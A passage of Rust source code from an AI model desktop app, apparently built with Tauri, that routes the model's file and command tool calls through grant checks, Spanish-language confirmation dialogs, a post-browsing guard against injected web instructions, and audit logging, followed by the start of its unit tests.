            detail: Some(if enabled { "enabled" } else { "disabled" }.to_string()),
        },
    )?;
    Ok(())
}

// ------------------------------------------------- model tool calls --
//
// The renderer can no longer propose or execute tool actions (the old
// tools_propose / tools_execute / tools_deny / tools_audit_tail IPC test
// surface is gone): only the model, through the chat core's tool loop, can
// ask for an action, and every single one goes through a native dialog.

/// Longest change preview shown in a confirmation dialog.
const PREVIEW_MAX_LINES: usize = 14;
const PREVIEW_MAX_CHARS: usize = 1_200;

/// The first lines of a proposal's unified diff, for the dialog.
fn diff_preview(diff: &str) -> String {
    let lines: Vec<&str> = diff
        .lines()
        .filter(|line| !line.starts_with("---") && !line.starts_with("+++"))
        .collect();
    let mut preview: String = lines
        .iter()
        .take(PREVIEW_MAX_LINES)
        .copied()
        .collect::<Vec<_>>()
        .join("\n")
        .chars()
        .take(PREVIEW_MAX_CHARS)
        .collect();
    if lines.len() > PREVIEW_MAX_LINES || preview.chars().count() >= PREVIEW_MAX_CHARS {
        preview.push_str("\n…");
    }
    preview
}

/// Plain-language confirmation for one proposed action (Spanish UI copy):
/// (dialog title, dialog text). Shows exactly what will be touched; for
/// writes, a short preview of the change (the proposal's diff). Reads never
/// echo any file content.
pub fn confirmation_text(
    action: &ToolAction,
    summary: &str,
    diff: Option<&str>,
) -> (String, String) {
    let (title, mut text) = confirmation_base(action, summary);
    if let Some(diff) = diff.filter(|diff| !diff.trim().is_empty()) {
        text.push_str("\n\nCambios:\n");
        text.push_str(&diff_preview(diff));
    }
    (title, text)
}

fn confirmation_base(action: &ToolAction, summary: &str) -> (String, String) {
    match action {
        ToolAction::ReadFile { path } => (
            "Leer un archivo".into(),
            format!("El asistente quiere LEER este archivo:\n\n{path}\n\n¿Se lo permites?"),
        ),
        ToolAction::ListFiles { path } => (
            "Ver una carpeta".into(),
            format!(
                "El asistente quiere VER qué hay en esta carpeta:\n\n{path}\n\n¿Se lo permites?"
            ),
        ),
        ToolAction::WriteFile { path, .. } => (
            "Crear o reemplazar un archivo".into(),
            format!(
                "El asistente quiere CREAR o REEMPLAZAR este archivo:\n\n{path}\n\n\
                 ({summary})\n\nSi el archivo ya existe, su contenido se sustituirá. \
                 ¿Se lo permites?"
            ),
        ),
        ToolAction::ReplaceFile { path, .. } => (
            "Modificar un archivo".into(),
            format!(
                "El asistente quiere MODIFICAR este archivo:\n\n{path}\n\n({summary})\n\n\
                 ¿Se lo permites?"
            ),
        ),
        ToolAction::RunCommand { cmd, cwd_in_grant } => (
            "Ejecutar una orden".into(),
            format!(
                "El asistente quiere EJECUTAR esta orden:\n\n{cmd}\n\nen la carpeta:\n\
                 {cwd_in_grant}\n\nUna orden puede cambiar cosas en tu equipo. \
                 ¿Se lo permites?"
            ),
        ),
        ToolAction::MovePath {
            from,
            to,
            overwrite,
        } => (
            "Mover o renombrar".into(),
            format!(
                "El asistente quiere MOVER o RENOMBRAR:\n\n{from}\n\na:\n\n{to}\n\n{}\
                 ¿Se lo permites?",
                if *overwrite && summary.contains("replaces the existing file") {
                    "Ya existe un archivo con ese nombre y se SUSTITUIRÁ.\n\n"
                } else {
                    ""
                }
            ),
        ),
        ToolAction::WriteWebsite { path, .. } => (
            "Guardar una web".into(),
            format!(
                "El asistente quiere GUARDAR la web que ha creado en:\n\n{path}\n\n{}\
                 Es un único archivo HTML, sin nada que se descargue de internet. \
                 ¿Se lo permites?",
                if summary.contains("replaces the existing file") {
                    "Ya existe un archivo con ese nombre y se SUSTITUIRÁ.\n\n"
                } else {
                    ""
                }
            ),
        ),
        ToolAction::SaveImage { path, .. } => (
            "Guardar una imagen".into(),
            format!(
                "El asistente quiere GUARDAR la imagen que ha creado en:\n\n{path}\n\n{}\
                 ¿Se lo permites?",
                if summary.contains("replaces the existing file") {
                    "Ya existe un archivo con ese nombre y se SUSTITUIRÁ.\n\n"
                } else {
                    ""
                }
            ),
        ),
        ToolAction::DeletePath { path } => (
            "Borrar".into(),
            if summary.contains("PERMANENT") {
                format!(
                    "El asistente quiere BORRAR DEFINITIVAMENTE:\n\n{path}\n\n\
                     No hay papelera disponible en este disco: NO se podrá recuperar. \
                     ¿Se lo permites?"
                )
            } else {
                format!(
                    "El asistente quiere BORRAR:\n\n{path}\n\nSe moverá a la papelera, \
                     desde donde podrás recuperarlo. ¿Se lo permites?"
                )
            },
        ),
    }
}

// ------------------------------------------------------ approval route --

/// How one proposal gets approved (S13/S14).
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize)]
#[serde(rename_all = "snake_case")]
pub enum ApprovalRoute {
    /// Every grant the action touches is in `allow` mode: no prompt.
    Auto,
    /// `ask` mode: an inline card in the chat stream.
    Inline,
    /// A computer-wide grant is involved and the action must ask: the
    /// native per-action dialog.
    Native,
}

/// Decide the approval route from the CURRENT store. Every end the
/// proposal touches (the source/cwd path and, for move_path, the
/// destination path) must be governed by `allow` for `Auto`, where the
/// governing mode is the STRICTEST of its resolved grant and every folder
/// grant covering that path ([`GrantsStore::governing_mode`], R22): a
/// folder in `ask` keeps asking even under a whole-computer `allow`. When
/// something asks, a computer-wide grant on either end routes to the
/// `Native` dialog, otherwise `Inline`. A missing grant or path fails
/// closed to `Inline` (execute rejects it anyway). run_command follows the
/// same rule through its cwd. The always-refused deny-lists were applied at
/// propose time and are applied again at execute time, so `Auto` never
/// reaches them.
pub fn approval_route(store: &GrantsStore, proposal: &PendingProposal) -> ApprovalRoute {
    let Some(grant_id) = proposal.grant_id.as_deref() else {
        return ApprovalRoute::Inline;
    };
    let ends = std::iter::once((grant_id, proposal.canonical_path.as_deref())).chain(
        proposal
            .dest_grant_id
            .as_deref()
            .map(|id| (id, proposal.dest_path.as_deref())),
    );
    let mut all_allow = true;
    let mut native = false;
    for (id, path) in ends {
        let (Some(grant), Some(path)) = (store.grant_by_id(id), path) else {
            return ApprovalRoute::Inline;
        };
        if grant.scope == GrantScope::ComputerWide {
            native = true;
        }
        if store.governing_mode(grant, path) != ApprovalMode::Allow {
            all_allow = false;
        }
    }
    if all_allow {
        ApprovalRoute::Auto
    } else if native {
        ApprovalRoute::Native
    } else {
        ApprovalRoute::Inline
    }
}

/// Actions the browsing guard covers: commands and every change to files,
/// including `write_website` (its temp folder can run without a prompt,
/// R24). Reads (`read_file`, `list_files`) stay free.
pub fn guarded_after_browsing(action_kind: &str) -> bool {
    matches!(
        action_kind,
        "run_command"
            | "write_file"
            | "replace_file"
            | "move_path"
            | "delete_path"
            | "save_image"
            | "write_website"
    )
}

/// The in-app browser protection on top of [`approval_route`]: once the
/// conversation's current task browsed the web (page content may carry
/// instructions), an action that would run without a prompt asks inline
/// instead, while the guard setting is on. Pure.
pub fn route_after_browsing(
    route: ApprovalRoute,
    action_kind: &str,
    browsed: bool,
    guard_on: bool,
    computer_wide: bool,
) -> ApprovalRoute {
    if route == ApprovalRoute::Auto && browsed && guard_on && guarded_after_browsing(action_kind) {
        // Same rule as `approval_route`: a whole-computer grant asks
        // through the native dialog the renderer cannot fake.
        if computer_wide {
            ApprovalRoute::Native
        } else {
            ApprovalRoute::Inline
        }
    } else {
        route
    }
}

/// Whether any end of the proposal is governed by a computer-wide grant.
fn touches_computer_wide(store: &GrantsStore, proposal: &PendingProposal) -> bool {
    [
        proposal.grant_id.as_deref(),
        proposal.dest_grant_id.as_deref(),
    ]
    .into_iter()
    .flatten()
    .filter_map(|id| store.grant_by_id(id))
    .any(|grant| grant.scope == GrantScope::ComputerWide)
}

/// The sentence the native dialog adds when only the browsing guard made
/// it ask.
pub const AFTER_BROWSING_NOTE: &str =
    "Se pregunta porque el asistente ha visitado páginas web en esta tarea.";

/// The approval request card for a stored proposal (built by the core).
pub fn approval_request(proposal: &PendingProposal) -> ApprovalRequest {
    let (title, text) = confirmation_text(
        &proposal.action,
        &proposal.summary,
        proposal.diff.as_deref(),
    );
    let (path, dest_path, command) = match &proposal.action {
        ToolAction::ReadFile { path }
        | ToolAction::ListFiles { path }
        | ToolAction::WriteFile { path, .. }
        | ToolAction::ReplaceFile { path, .. }
        | ToolAction::DeletePath { path }
        | ToolAction::SaveImage { path, .. }
        | ToolAction::WriteWebsite { path, .. } => (Some(path.clone()), None, None),
        ToolAction::MovePath { from, to, .. } => (Some(from.clone()), Some(to.clone()), None),
        ToolAction::RunCommand { cmd, cwd_in_grant } => {
            (Some(cwd_in_grant.clone()), None, Some(cmd.clone()))
        }
    };
    ApprovalRequest {
        approval_id: String::new(),
        conversation_id: proposal.conversation_id,
        action: proposal.action.kind().to_string(),
        title,
        text,
        summary: proposal.summary.clone(),
        path,
        dest_path,
        command,
        diff_preview: proposal
            .diff
            .as_deref()
            .filter(|diff| !diff.trim().is_empty())
            .map(diff_preview),
        permanent: proposal.permanent_delete,
        expires_in_secs: PROPOSAL_TTL.as_secs(),
        after_browsing: false,
        share: None,
        action_summary: None,
        in_chrome: false,
    }
}

/// The two user-facing approval affordances. Production: native dialog +
/// inline card over IPC ([`AppApprover`]); tests: a recording fake.
pub(crate) trait Approver {
    /// Native per-action dialog (computer-wide).
    fn native(&self, title: String, text: String) -> impl Future<Output = bool> + Send;
    /// Inline card: `request.approval_id` is empty, the approver registers
    /// the pending request and fills it in.
    fn inline(&self, request: ApprovalRequest) -> impl Future<Output = bool> + Send;
    /// Told the outcome of a native decision (informational only: the
    /// renderer counts approvals for its allow-mode suggestion).
    fn native_decided(&self, _request: &ApprovalRequest, _granted: bool) {}
}

/// `tools://approval-native` payload: the outcome of a native per-action
/// dialog. Informational; it carries no capability.
#[derive(Debug, Clone, Serialize)]
pub struct NativeDecision {
    pub conversation_id: Option<i64>,
    pub action: String,
    pub path: Option<String>,
    pub granted: bool,
    /// Asked only because of the post-browsing guard (the chat counts it
    /// towards the browser suggestion).
    pub after_browsing: bool,
}

/// Route and obtain approval for a stored proposal. `Auto` is audited as an
/// approval by mode; a declined/expired prompt discards the proposal
/// (audited deny) and returns `declined`.
pub(crate) async fn approve_proposal<A: Approver>(
    dir: &Path,
    state: &ToolsState,
    approver: &A,
    proposal: &PendingProposal,
) -> Result<ApprovalRoute, Rejection> {
    let mut store = load_store(dir)?;
    // The session temp folder is not in `tools.json`: route it with the
    // mode it inherits from the conversation's selected folders (R24).
    let mode = scratch_grant_mode(
        &proposal.action,
        scratch_mode(
            &store,
            &proposal.profile_id,
            state
                .conversation_scope(proposal.conversation_id)
                .as_deref(),
        ),
    );
    store.grants.extend(
        session_grants(state, proposal)
            .into_iter()
            .map(|mut grant| {
                grant.mode = mode;
                grant
            }),
    );
    let base = approval_route(&store, proposal);
    let route = route_after_browsing(
        base,
        proposal.action.kind(),
        state.browsed(proposal.conversation_id),
        !browser_allows(store.browser_mode, state.browser_session_allowed()),
        touches_computer_wide(&store, proposal),
    );
    let after_browsing = base != route;
    let approved = match route {
        ApprovalRoute::Auto => {
            audit_event(
                dir,
                AuditEntry {
                    ts: audit::timestamp_now_rfc3339(),
                    event: "approve".into(),
                    action: proposal.action.kind().into(),
                    outcome: "ok".into(),
                    grant_id: proposal.grant_id.clone(),
                    profile_id: Some(proposal.profile_id.clone()),
                    detail: Some("approved by the grant's allow mode (no prompt)".into()),
                },
            )?;
            true
        }
        ApprovalRoute::Native => {
            let (title, mut text) = confirmation_text(
                &proposal.action,
                &proposal.summary,
                proposal.diff.as_deref(),
            );
            if after_browsing {
                audit_after_browsing(dir, proposal)?;
                text = format!("{text}\n\n{AFTER_BROWSING_NOTE}");
            }
            let granted = approver.native(title, text).await;
            let mut decided = approval_request(proposal);
            decided.after_browsing = after_browsing;
            approver.native_decided(&decided, granted);
            granted
        }
        ApprovalRoute::Inline => {
            let mut request = approval_request(proposal);
            // The card says why it asks although the folder allows.
            request.after_browsing = after_browsing;
            if after_browsing {
                audit_after_browsing(dir, proposal)?;
            }
            approver.inline(request).await
        }
    };
    if !approved {
        deny(dir, state, &proposal.id).map_err(|msg| Rejection::new("io", msg))?;
        return Err(Rejection::new(
            "declined",
            "the user did not allow this action",
        ));
    }
    Ok(route)
}

/// Audit that allow mode was suspended by the post-browsing guard.
fn audit_after_browsing(dir: &Path, proposal: &PendingProposal) -> Result<(), Rejection> {
    audit_event(
        dir,
        AuditEntry {
            ts: audit::timestamp_now_rfc3339(),
            event: "approve".into(),
            action: proposal.action.kind().into(),
            outcome: "asked".into(),
            grant_id: proposal.grant_id.clone(),
            profile_id: Some(proposal.profile_id.clone()),
            detail: Some("allow mode suspended: the assistant browsed the web in this task".into()),
        },
    )
}

/// Production approver: native dialogs through the dialog plugin, inline
/// cards through `tools://approval-request` / `tools_approval_respond`.
pub(crate) struct AppApprover {
    pub app: AppHandle,
}

/// Emits `tools://approval-resolved` for one inline request when dropped.
struct ResolvedOnDrop {
    app: AppHandle,
    approval_id: String,
    granted: bool,
}

impl Drop for ResolvedOnDrop {
    fn drop(&mut self) {
        let approval_id = std::mem::take(&mut self.approval_id);
        let resolved = approvals::ApprovalResolved {
            approval_id,
            granted: self.granted,
        };
        let _ = self.app.emit("tools://approval-resolved", resolved);
    }
}

impl Approver for AppApprover {
    fn native(&self, title: String, text: String) -> impl Future<Output = bool> + Send {
        let app = self.app.clone();
        async move {
            off_main_thread(move || native_confirm(&app, &title, text, "Permitir", "No permitir"))
                .await
                .unwrap_or(false)
        }
    }

    fn inline(&self, mut request: ApprovalRequest) -> impl Future<Output = bool> + Send {
        let app = self.app.clone();
        async move {
            let state = app.state::<ToolsState>();
            let Ok(ticket) = state.approvals.register() else {
                return false;
            };
            request.approval_id = ticket.id.clone();
            if app.emit("tools://approval-request", &request).is_err() {
                return false;
            }
            // Resolved when answered or expired, and also when this wait is
            // abandoned (its task was stopped): the card closes either way.
            let mut resolved = ResolvedOnDrop {
                app: app.clone(),
                approval_id: ticket.id.clone(),
                granted: false,
            };
            resolved.granted = ticket.wait(PROPOSAL_TTL).await;
            resolved.granted
        }
    }

    fn native_decided(&self, request: &ApprovalRequest, granted: bool) {
        let _ = self.app.emit(
            "tools://approval-native",
            NativeDecision {
                conversation_id: request.conversation_id,
                action: request.action.clone(),
                path: request.path.clone(),
                granted,
                after_browsing: request.after_browsing,
            },
        );
    }
}

/// Answer a pending inline approval (S14). The renderer can only answer a
/// request the core created and is still waiting on; anything else is
/// rejected (`unknown_approval`) and audited as a security signal.
#[tauri::command]
pub fn tools_approval_respond(
    app: AppHandle,
    approval_id: String,
    granted: bool,
) -> Result<(), Rejection> {
    let state = app.state::<ToolsState>();
    let result = state.approvals.respond(&approval_id, granted);
    if let Err(rejection) = &result {
        let dir = data_dir(&app).map_err(|err| Rejection::new("io", err))?;
        audit_event(
            &dir,
            AuditEntry {
                ts: audit::timestamp_now_rfc3339(),
                event: "approve".into(),
                action: "unknown".into(),
                outcome: "rejected".into(),
                grant_id: None,
                profile_id: None,
                detail: Some(format!("{}: {}", rejection.kind, rejection.message)),
            },
        )?;
    }
    result
}

/// The model asked for a tool action during a chat (chat.rs tool loop):
/// propose (grant + scope validation, audit) → approval by route (no
/// prompt in `allow` mode, inline card in `ask` mode, native dialog for
/// computer-wide) → execute the exact stored action. A declined or expired
/// approval is audited as a deny and reported as `declined`.
pub(crate) async fn run_model_action(
    app: &AppHandle,
    profile_id: &str,
    conversation_id: i64,
    action: ToolAction,
) -> Result<ToolOutcome, Rejection> {
    let turn = crate::process::Owner::Turn;
    run_model_action_as(app, profile_id, conversation_id, action, turn).await
}

/// [`run_model_action`] on behalf of `owner`: the commands it runs are
/// registered under that owner, so stopping the turn or one subagent run
/// ends only its own commands.
pub(crate) async fn run_model_action_as(
    app: &AppHandle,
    profile_id: &str,
    conversation_id: i64,
    action: ToolAction,
    owner: crate::process::Owner,
) -> Result<ToolOutcome, Rejection> {
    let dir = data_dir(app).map_err(|err| Rejection::new("io", err))?;
    let proposal = {
        let state = app.state::<ToolsState>();
        propose(&dir, &state, profile_id, Some(conversation_id), &action)?
    };
    let approver = AppApprover { app: app.clone() };
    {
        let state = app.state::<ToolsState>();
        approve_proposal(&dir, &state, &approver, &proposal).await?;
    }
    // Execution may run a command for up to 120 s: keep it off the runtime.
    let exec_app = app.clone();
    let proposal_id = proposal.id.clone();
    off_main_thread(move || {
        let _owner = crate::process::OwnerScope::enter(owner);
        let state = exec_app.state::<ToolsState>();
        execute(&dir, &state, &proposal_id)
    })
    .await
    .unwrap_or_else(|| Err(Rejection::new("io", "tool execution was interrupted")))
}

// ------------------------------------------- generate_image save_path --

/// Outcome of a `generate_image` `save_path` copy (round 6).
#[derive(Debug)]
pub enum ImageSave {
    /// Copied to `save_path`, inside a grant, approved by the grant's mode.
    Saved(ToolOutcome),
    /// `save_path` is outside every grant of the conversation: the copy
    /// went to the session temp folder instead (always with the inline
    /// approval) and the model is told to ask the user for the folder.
    SavedToTemp {
        requested: String,
        outcome: ToolOutcome,
    },
    /// Not saved anywhere (declined, deny-list, missing folder, …).
    /// `outside`: the requested path was outside every grant.
    Failed {
        requested: String,
        outside: bool,
        rejection: Rejection,
    },
}

impl ImageSave {
    /// The file the image was copied to, when the copy happened.
    pub fn saved_path(&self) -> Option<&str> {
        match self {
            ImageSave::Saved(outcome) | ImageSave::SavedToTemp { outcome, .. } => {
                outcome.produced.first().map(String::as_str)
            }
            ImageSave::Failed { .. } => None,
        }
    }
}

/// Whether `save_path` is outside every grant the conversation may use
/// (the only case that falls back to the session temp folder; any other
/// rejection — deny-list, traversal, bad extension — is reported as is).
fn outside_every_grant(
    dir: &Path,
    state: &ToolsState,
    profile_id: &str,
    conversation_id: i64,
    save_path: &str,
) -> Result<bool, Rejection> {
    let store = effective_store(&load_store(dir)?, state, profile_id, Some(conversation_id))?;
    Ok(matches!(
        grants::resolve_under_grant(&store, profile_id, save_path),
        Err(rejection) if rejection.kind == "escape" || rejection.kind == "no_grant"
    ))
}

/// Copy a just-generated image (`source`, under `app_data/images`) to the
/// model's `save_path`: propose a [`ToolAction::SaveImage`] (write_file's
/// rules: grant scope, deny-list, symlink walk), approve it by the grant's
/// route, execute. A `save_path` outside every grant targets the session
/// temp folder instead (inline approval, the card shows that destination).
pub(crate) async fn save_generated_image<A: Approver>(
    dir: &Path,
    state: &ToolsState,
    approver: &A,
    profile_id: &str,
    conversation_id: i64,
    source: &Path,
    save_path: &str,
) -> ImageSave {
    let requested = save_path.trim().to_string();
    let outside = match outside_every_grant(dir, state, profile_id, conversation_id, &requested) {
        Ok(outside) => outside,
        Err(rejection) => {
            return ImageSave::Failed {
                requested,
                outside: false,
                rejection,
            };
        }
    };
    let target = if outside {
        // Keep the requested file name when it is an image name (its
        // extension is then matched to the image's format by
        // `validate_save_image`), else the generated one; never any of the
        // requested folders.
        let requested_name = Path::new(&requested)
            .file_name()
            .filter(|name| {
                Path::new(name).extension().is_some_and(|ext| {
                    ["png", "jpg", "jpeg"]
                        .iter()
                        .any(|e| ext.eq_ignore_ascii_case(e))
                })
            })
            .or_else(|| source.file_name())
            .map(PathBuf::from)
            .unwrap_or_else(|| PathBuf::from("image.png"));
        state
            .scratch_dir(conversation_id)
            .join(requested_name)
            .display()
            .to_string()
    } else {
        requested.clone()
    };
    let action = ToolAction::SaveImage {
        source: source.display().to_string(),
        path: target,
    };
    let result: Result<ToolOutcome, Rejection> = async {
        let proposal = propose_in(
            dir,
            state,
            profile_id,
            Some(conversation_id),
            &action,
            outside,
        )?;
        approve_proposal(dir, state, approver, &proposal).await?;
        execute(dir, state, &proposal.id)
    }
    .await;
    match result {
        Ok(outcome) if outside => ImageSave::SavedToTemp { requested, outcome },
        Ok(outcome) => ImageSave::Saved(outcome),
        Err(rejection) => ImageSave::Failed {
            requested,
            outside,
            rejection,
        },
    }
}

/// [`save_generated_image`] against the running app (inline cards over
/// IPC, native dialog for computer-wide).
pub(crate) async fn save_model_image(
    app: &AppHandle,
    profile_id: &str,
    conversation_id: i64,
    source: &Path,
    save_path: &str,
) -> ImageSave {
    let dir = match data_dir(app) {
        Ok(dir) => dir,
        Err(err) => {
            return ImageSave::Failed {
                requested: save_path.to_string(),
                outside: false,
                rejection: Rejection::new("io", err),
            };
        }
    };
    let approver = AppApprover { app: app.clone() };
    let state = app.state::<ToolsState>();
    save_generated_image(
        &dir,
        &state,
        &approver,
        profile_id,
        conversation_id,
        source,
        save_path,
    )
    .await
}

// ------------------------------------------------------ write_website --

/// R20-D: write a validated website into the conversation's session temp
/// folder as `website-<slug>.html`, through the core's write rules:
/// propose a [`ToolAction::WriteWebsite`] confined to that folder, approve
/// (the folder's mode follows the selected folders, [`scratch_mode`]),
/// execute.
pub(crate) async fn write_website_in<A: Approver>(
    dir: &Path,
    state: &ToolsState,
    approver: &A,
    profile_id: &str,
    conversation_id: i64,
    draft: &website::WebsiteDraft,
) -> Result<ToolOutcome, Rejection> {
    let action = ToolAction::WriteWebsite {
        path: state
            .scratch_dir(conversation_id)
            .join(draft.file_name())
            .display()
            .to_string(),
        content: draft.html.clone(),
    };
    let proposal = propose_in(dir, state, profile_id, Some(conversation_id), &action, true)?;
    approve_proposal(dir, state, approver, &proposal).await?;
    let outcome = execute(dir, state, &proposal.id)?;
    // The gating marker of the sandboxed site preview: this exact file,
    // with these exact validated bytes, was written by write_website.
    if let Some(written) = outcome.produced.first() {
        state.record_website(Path::new(written), draft.html.as_bytes());
    }
    Ok(outcome)
}

/// [`write_website_in`] against the running app.
pub(crate) async fn write_model_website(
    app: &AppHandle,
    profile_id: &str,
    conversation_id: i64,
    draft: &website::WebsiteDraft,
) -> Result<ToolOutcome, Rejection> {
    let dir = data_dir(app).map_err(|err| Rejection::new("io", err))?;
    let approver = AppApprover { app: app.clone() };
    let state = app.state::<ToolsState>();
    write_website_in(&dir, &state, &approver, profile_id, conversation_id, draft).await
}

/// R20-D: a READ grant over this run's session temp folders (every
/// conversation's), for the preview and the share reader, so a file the
/// user approved into a session folder (a website, a saved image) can be
/// opened and shared. Never in `tools.json`, never a write grant: tool
/// writes still resolve the per-conversation scratch grant. A realm switch
/// starts a new session namespace, so another user's folders never match.
/// None until a session folder exists.
pub fn session_read_grant(state: &ToolsState, profile_id: &str) -> Option<grants::Grant> {
    let root = state.scratch_dir(0).parent()?.to_path_buf();
    let canonical = std::fs::canonicalize(root).ok()?;
    Some(grants::Grant {
        id: format!("{SCRATCH_GRANT_PREFIX}session"),
        canonical_path: canonical,
        granted_at: audit::timestamp_now_rfc3339(),
        profile_id: profile_id.to_string(),
        scope: GrantScope::Folder,
        mode: ApprovalMode::Ask,
    })
}

/// The `save` field of the `generate_image` tool result.
pub fn image_save_for_model(save: &ImageSave) -> serde_json::Value {
    const ASK_FOR_FOLDER: &str = "It is outside the user's working folders. Tell the user and \
         ask them to add that folder in the folder picker; once it is a working folder you can \
         save there.";
    match save {
        ImageSave::Saved(outcome) => serde_json::json!({
            "saved": true,
            "saved_to": outcome.produced.first(),
        }),
        ImageSave::SavedToTemp { requested, outcome } => serde_json::json!({
            "saved": true,
            "saved_to": outcome.produced.first(),
            "requested_path": requested,
            "message": format!(
                "NOT saved at the requested path: {ASK_FOR_FOLDER} Meanwhile it was saved \
                 to this session's temporary folder (saved_to)."
            ),
        }),
        ImageSave::Failed {
            requested,
            outside,
            rejection,
        } => {
            let message = if *outside {
                format!("NOT saved: {ASK_FOR_FOLDER}")
            } else {
                format!(
                    "NOT saved at save_path ({}). Tell the user; if they declined, do not retry.",
                    rejection.message
                )
            };
            serde_json::json!({
                "saved": false,
                "requested_path": requested,
                "error": rejection.kind,
                "message": message,
            })
        }
    }
}

/// Where the assistant may work for one profile.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Workspace {
    /// Canonical grant roots (folders, or `$HOME` in computer-wide mode).
    pub roots: Vec<PathBuf>,
    pub computer_wide: bool,
    pub run_command: bool,
    /// Set when the conversation has NO folder selected: the only root is
    /// this session temp folder, and the model is told to ask where to
    /// save before writing.
    pub scratch: Option<PathBuf>,
}

/// The profile's workspace, or None when no folder is granted (the chat
/// then offers no file tools at all).
pub fn workspace_from_store(store: &GrantsStore, profile_id: &str) -> Option<Workspace> {
    let grants = store.grants_for(profile_id);
    let roots: Vec<PathBuf> = grants
        .iter()
        .map(|grant| grant.canonical_path.clone())
        .collect();
    if roots.is_empty() {
        return None;
    }
    let scratch = grants
        .iter()
        .find(|grant| grant.id.starts_with(SCRATCH_GRANT_PREFIX))
        .map(|grant| grant.canonical_path.clone());
    Some(Workspace {
        roots,
        computer_wide: store.computer_wide_grant(profile_id).is_some(),
        run_command: store.tools_allow_run_command,
        scratch,
    })
}

/// The workspace one conversation sees ([`effective_store`]).
pub fn workspace_for_conversation_in(
    dir: &Path,
    state: &ToolsState,
    profile_id: &str,
    conversation_id: i64,
) -> Option<Workspace> {
    let store = grants::load_or_seed(dir).ok()?;
    let store = effective_store(&store, state, profile_id, Some(conversation_id)).ok()?;
    workspace_from_store(&store, profile_id)
}

/// [`workspace_for_conversation_in`] against the app's own tools store.
pub(crate) fn workspace_for(
    app: &AppHandle,
    profile_id: &str,
    conversation_id: i64,
) -> Option<Workspace> {
    let dir = data_dir(app).ok()?;
    let state = app.state::<ToolsState>();
    workspace_for_conversation_in(&dir, &state, profile_id, conversation_id)
}

/// Audit an in-app browser approval (the site's host only: never a URL
/// path, a page or what was typed). Best-effort.
pub(crate) fn audit_browser(
    app: &AppHandle,
    profile_id: &str,
    action: &str,
    granted: bool,
    host: &str,
) {
    let Ok(dir) = data_dir(app) else {
        return;
    };
    let _ = audit_event(
        &dir,
        AuditEntry {
            ts: audit::timestamp_now_rfc3339(),
            event: if granted { "approve" } else { "deny" }.into(),
            action: action.into(),
            outcome: "ok".into(),
            grant_id: None,
            profile_id: Some(profile_id.to_string()),
            detail: Some(format!("host {host}")),
        },
    );
}

// --------------------------------------------------------------- tests --

#[cfg(test)]
mod tests {
    use super::*;
    use std::fs;

    // ---- round 17: output roles ------------------------------------------

    #[test]
    fn a_command_declares_its_document_the_deliverable_and_the_rest_byproducts() {
        // The owner's slide deck turn: the render command leaves the PDF,
        // a cover rasterisation named after it, and slide renders.
        let produced: Vec<String> = [
            "/w/Cristian-Cordova-Helmcode.pdf",
            "/w/Cristian-Cordova-Helmcode.pdf.png",
            "/w/s0.png",
            "/w/fonts/Roboto-Regular.ttf",
        ]
        .iter()
        .map(|p| p.to_string())
        .collect();
        assert_eq!(
            declare_outputs("run_command", &produced),
            vec![
                DeclaredOutput::deliverable(
                    "/w/Cristian-Cordova-Helmcode.pdf",
                    DeliverableKind::Document
                ),
                DeclaredOutput::byproduct("/w/Cristian-Cordova-Helmcode.pdf.png"),
                DeclaredOutput::byproduct("/w/s0.png"),
                DeclaredOutput::byproduct("/w/fonts/Roboto-Regular.ttf"),
            ]
        );
    }

    #[test]
    fn document_formats_are_recognised_case_insensitively() {
        for path in [
            "/a/x.pdf",
            "/a/X.PDF",
            "/a/deck.pptx",
            "/a/q.xlsx",
            "/a/r.docx",
            "/a/b.odt",
        ] {
            assert!(is_document_path(path), "{path}");
        }
        for path in [
            "/a/x.pdf.png",
            "/a/index.html",
            "/a/check.js",
            "/a/pdf",
            "/a/notes.md",
        ] {
            assert!(!is_document_path(path), "{path}");
        }
    }

    #[test]
    fn a_renamed_document_stays_the_deliverable_and_writes_are_undeclared() {
        assert_eq!(
            declare_outputs("move_path", &["/w/final.pdf".to_string()]),
            vec![DeclaredOutput::deliverable(
                "/w/final.pdf",
                DeliverableKind::Document
            )]
        );
        assert!(declare_outputs("move_path", &["/w/a.png".to_string()]).is_empty());
        // write_file / replace_file: byproduct unless the final message
        // names the file (the renderer's rule), so nothing is declared.
        for kind in [
            "write_file",
            "replace_file",
            "save_image",
            "read_file",
            "delete_path",
        ] {
            assert!(
                declare_outputs(kind, &["/w/report.pdf".to_string()]).is_empty(),
                "{kind}"
            );
        }
    }

    #[test]
    fn declared_outputs_serialize_as_the_renderer_expects() {
        let value = serde_json::to_value(DeclaredOutput::deliverable(
            "/w/a.pdf",
            DeliverableKind::Document,
        ))
        .expect("json");
        assert_eq!(
            value,
            serde_json::json!({ "path": "/w/a.pdf", "role": "deliverable", "kind": "document" })
        );
        let value = serde_json::to_value(DeclaredOutput::byproduct("/w/p1.png")).expect("json");
        assert_eq!(
            value,
            serde_json::json!({ "path": "/w/p1.png", "role": "byproduct", "kind": null })
        );
    }

    /// Tempdir whose guard stays alive: callers MUST keep the returned
    /// TempDir bound for the whole test.
    fn tempdir() -> (PathBuf, tempfile::TempDir) {
        let tmp = tempfile::tempdir().expect("tempdir");
        (tmp.path().to_path_buf(), tmp)
    }

    /// Canonicalized folder path (macOS temp dirs sit behind symlinks).
    fn canon(p: &Path) -> PathBuf {
        fs::canonicalize(p).expect("canonicalize")
    }

    /// App-data-style dir with one grant "g1" (profile nan) on `folder`.
    /// Opt this store into the browser's `ask` mode (the default is `allow`
    /// since 0.2.16): the after-browsing guard only runs there.
    fn browser_asks(dir: &Path) {
        let mut store = grants::load_or_seed(dir).expect("load");
        store.browser_mode = ApprovalMode::Ask;
        grants::save(dir, &store).expect("save");
    }

    fn granted_dir(folder: &Path) -> (PathBuf, tempfile::TempDir) {
        let tmp = tempfile::tempdir().expect("tempdir");
        let mut store = grants::default_store();
        store
            .add_grant("g1".into(), "nan", canon(folder), "t".into())
            .expect("add grant");
        grants::save(tmp.path(), &store).expect("save store");
        (tmp.path().to_path_buf(), tmp)
    }

    fn enabled_dir(folder: &Path) -> (PathBuf, tempfile::TempDir) {
        let (dir, guard) = granted_dir(folder);
        let mut store = grants::load_or_seed(&dir).expect("load");
        store.set_run_command_enabled(true);
        grants::save(&dir, &store).expect("save");
        (dir, guard)
    }

    fn state() -> ToolsState {
        ToolsState::default()
    }

    fn propose_ok(dir: &Path, st: &ToolsState, action: &ToolAction) -> PendingProposal {
        propose(dir, st, "nan", None, action).expect("propose ok")
    }

    // ------------------------------------------------------------ parse --

    #[test]
